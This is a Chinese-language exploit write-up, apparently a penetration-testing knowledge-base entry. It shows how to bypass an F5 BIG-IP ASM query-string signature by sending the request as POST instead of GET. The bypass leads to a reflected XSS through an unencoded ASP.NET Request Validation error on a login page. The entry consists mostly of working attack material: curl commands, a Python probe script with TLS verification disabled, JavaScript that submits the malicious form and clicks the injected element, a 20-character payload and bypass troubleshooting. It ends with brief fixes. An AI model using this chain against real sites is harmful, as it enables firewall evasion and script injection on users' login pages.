# F5 ASM 查询串签名方法维缺口 → ASP.NET Request Validation 未编码回显反射型 XSS

## 0. 结论一句话

F5 ASM 的查询串内容签名只对 **GET** 生效；同一查询串改用 **POST** 可直达源站 ASP.NET。ASP.NET Request Validation 的拒绝消息把查询串值 **原样未编码** 写进登录页 `#secLogin_lblError`，仅保留前 20 字符，因此 `<a onclick=alert(1)>`（正好 20 字符）可构成完整标签，点击后在源站域执行 JS。

无账号、无会话；需要诱导受害者发起一次 POST 表单提交并点击一次。

## 1. 前置条件

- 站点前置 F5 BIG-IP ASM，被拦响应特征：HTTP 200 + 固定长度（本例 9819 字节）+ `<title>Solicitud Rechazada</title>`，响应头无源站痕迹（无 X-OneAgent / dtCookie / TS01*）。
- 源站为 IIS 7 + ASP.NET WebForms 2.0，登录页存在把 Request Validation 错误写进页面标签的分支（典型文案：`A potentially dangerous Request.QueryString value was detected from the client (?=...)`）。
- 匿名可达；本机有 fake-ip / 企业代理时 curl 必须 `--noproxy '*'`，否则拿到代理页造成假 200。
- 限速 ≥2s/请求。

## 2. 拦截形态基线

```bash
curl -sk --noproxy '*' -o /tmp/base.html -w '%{http_code} %{size_download}\n' \
  'https://<HOST>/<APP>/login/login.aspx?zzq28694=%3Ca%20onclick%3Dalert(1)%3E'
grep -o '<title>[^<]*</title>' /tmp/base.html
```

期望：`200 9819`，title = `Solicitud Rechazada`。这证明载荷在 GET 信道被边缘签名拦下，不是源站拒绝。

## 3. 方法维对照：GET → POST

```bash
curl -sk --noproxy '*' -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'zzq=1' \
  'https://<HOST>/<APP>/login/login.aspx?zzq28694=%3Ca%20onclick%3Dalert(1)%3E' \
  -o /tmp/post.html -w '%{http_code} %{size_download}\n'
```

期望：返回真实登录页（本例 `200 18056`，title `Módulo de Usuarios`），不再是 9819。

关键回显（未编码）：

```
A potentially dangerous Request.QueryString value was detected from the client (zzq28694="<a onclick=alert(1)>").
```

同时 form action 会反射编码后的查询串：

```
login.aspx?zzq28694=%3ca+onclick%3dalert(1)%3e
```

## 4. 最小脚本（只做判断，不落地任何真实数据）

```python
import http.client, ssl

HOST = "mdu.example.com"                 # 换成目标 ASP.NET 虚拟主机
PATH = "/mdu/login/login.aspx?zzq28694=%3Ca%20onclick%3Dalert(1)%3E"

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
try:
    ctx.set_ciphers("DEFAULT@SECLEVEL=1")   # 老套件站点
except ssl.SSLError:
    pass

def req(method, body=None):
    c = http.client.HTTPSConnection(HOST, 443, context=ctx, timeout=20)
    h = {"User-Agent": "Mozilla/5.0"}
    if body is not None:
        h["Content-Type"] = "application/x-www-form-urlencoded"
    c.request(method, PATH, body=body, headers=h)
    r = c.getresponse()
    return r.status, r.read().decode("utf-8", "replace")

st, b = req("GET")
print("GET ", st, len(b), "blocked" if "Solicitud Rechazada" in b else "passed")

st, b = req("POST", "zzq=1")
print("POST", st, len(b), "blocked" if "Solicitud Rechazada" in b else "passed")
i = b.find('zzq28694="')
print(b[i:i + 140])
```

判据：GET 分支 `blocked`、POST 分支 `passed` 且打印片段中出现未编码的 `<a onclick=alert(1)>`。

## 5. 真实浏览器确认执行

“响应正文里有未编码标签”不足以定 XSS，必须确认浏览器把它解析成元素并触发：

```javascript
// 在目标站点任意正常页面执行（同源，避免跨域限制表单提交）
const url = "https://<HOST>/<APP>/login/login.aspx?zzq28694=%3Ca%20onclick%3Dalert(1)%3E";
const f = document.createElement("form");
f.method = "POST";
f.action = url;
const i = document.createElement("input");
i.type = "hidden"; i.name = "zzq"; i.value = "1";
f.appendChild(i);
document.body.appendChild(f);
f.submit();
```

页面加载后（用 Playwright 等）：

```javascript
const a = document.querySelector("#secLogin_lblError a");
a.outerHTML;   // 期望 <a onclick="alert(1)">").</a>
a.getAttribute("onclick");  // 期望 alert(1)
a.click();     // 应触发 alert dialog，message = 1
```

Playwright 侧可用 `page.on("dialog", ...)` 捕获 `["alert" dialog with message "1"]`。

## 6. 载荷长度约束

Request Validation 错误消息只保留前 **20** 字符：

```
<a onclick=alert(1)>     ← 20 字符，恰好完整
```

更长 payload 会被截断成残缺标签，必须把有效载荷压缩进 20 字符，或改走其它反射点/参数。

## 7. 失败排查

| 现象 | 原因 |
|---|---|
| POST 仍 9819 | 该 vhost/策略对 POST 查询串也签名；缺口非通用，换形态或换目标 |
| POST 返回源站但无错误页 | 查询串未触发 Request Validation，用 `%3C` `%3E` 显式编码再试 |
| 有未编码标签但点击无 dialog | 标签被截断、被写进属性上下文，或 CSP 拦内联 handler |
| 体里 `<script>` 仍 9819 | 正常，缺口只在查询串维度 |
| 拿到 200 但内容像代理页 | 未加 `--noproxy '*'` |

## 8. 修复建议

- 错误消息按 HTML 上下文统一编码（不要直接拼 `.Text`）。
- ASM 对查询串签名不要按方法区分，POST 与 GET 采用一致策略。
- 登录页加 CSP 并禁用内联事件处理器作为纵深防御。

## 9. 关联条目

- `f5-asm-querystring-signature-get-only-method-scope`（id=1152，finding 905）：同一站点的方法维控制缺口，无 sink、无执行证据，**本条目是它的可利用落地**，不合并。
- `f5-asm-multipart-missing-content-disposition-body-signature`（id=965）：无关的请求体 fail-open 原语，别混用。